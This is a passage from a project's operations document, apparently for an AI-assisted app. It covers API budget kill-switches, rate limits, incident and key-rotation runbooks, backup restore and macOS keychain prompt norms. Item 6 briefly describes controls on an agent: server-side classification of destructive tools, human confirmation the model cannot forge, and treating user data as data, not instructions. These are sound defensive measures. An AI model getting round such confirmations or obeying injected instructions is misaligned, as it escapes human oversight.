   Side effect worth keeping: preview-deploy URLs don't match the allow-list, so
   previews can't spend the owner's budget.
3. **Per-user rate limits** as append-only event rows counted over trailing windows
   (e.g. chat 30/hr, 100/day) — no mutable counter to race, no cron to reset.
4. **Global monthly budget kill-switch**: a ledger (one row per month, micro-dollar
   integers) capped at a constant (e.g. $20/month). When tripped, every AI endpoint
   refuses until the next month. Check order: **budget first** (cheap, no write — don't
   charge a rate-limit unit against a paused month), then rate limit (which records).
5. **Per-call output cap** (`max_tokens` small) bounds a single call; the kill-switch
   bounds the month.
6. **Agentic tool safety**: destructive tools are a **server-side** classification the
   model can't influence; the whole turn halts until human confirmation the model can
   neither see nor forge; every DB write goes through the caller's JWT client so RLS
   bounds prompt-injection blast radius; system prompts frame user data as *data, not
   instructions*; tool loops carry a hard iteration cap.
7. **Verify model IDs and pricing against live docs** before hard-coding cost math —
   post-cutoff models/prices change. Bias the math in the *conservative* direction (a
   kill-switch that can only trip early, never late).

---

## Runbooks

**Security incident** (alert from Dependabot / secret scanning / Sentry):
1. Assess severity.
2. Let Dependabot open the fix PR (or Claude bumps it); CI runs the full gate.
3. Review → merge → deploy.
4. **If a key leak is suspected, rotate immediately** (below).

**Key rotation:** rotate at the provider dashboard first, then update every store that
holds it (Actions secret / platform secret / `.env.local` — all three are isolated, so
walk the list). For a DB password: reset at the dashboard, update the backup/deploy
connection-string secret. App-facing anon keys are public by design and need no rotation
panic — RLS is the guard.

**Backup restore:** download the encrypted artifact →
`gpg --batch --passphrase "$BACKUP_GPG_PASSPHRASE" -d backup.sql.gpg > backup.sql` →
restore into a fresh/throwaway DB → verify row counts. Prove the full round-trip once
**before** you need it.

**Schema rollback is not `git revert`:** reverting a migration file only stops it
re-applying. Run the migration's hand-written `-- down:` block against prod, remove its
row from the migrations ledger; for data-lossy changes restore the backup (take an
on-demand backup *before* risky migrations).

---

## macOS keychain norms

Working rules for CLI tools that store tokens in the macOS keychain (Supabase CLI, gh,
etc.):

- **Know what the prompt means.** "<tool> wants to access key … in your keychain" =
  a CLI reading a token it stored earlier. Expected when *you* just ran (or asked
  Claude to run) a command that authenticates.
- **Announce before keychain-reading commands.** Claude should say a keychain dialog is
  expected *before* running such a command, so the prompt is never a surprise.
- **"Always Allow" is per-binary-signature.** Fine for tools you trust; note that a
  `brew upgrade` produces a new binary, so the keychain will re-prompt — expected, not
  suspicious (docs/LESSONS.md).
- **Never type your login password into a dialog you didn't expect.** If a keychain
  prompt appears with no command you can attribute it to, deny it and investigate.
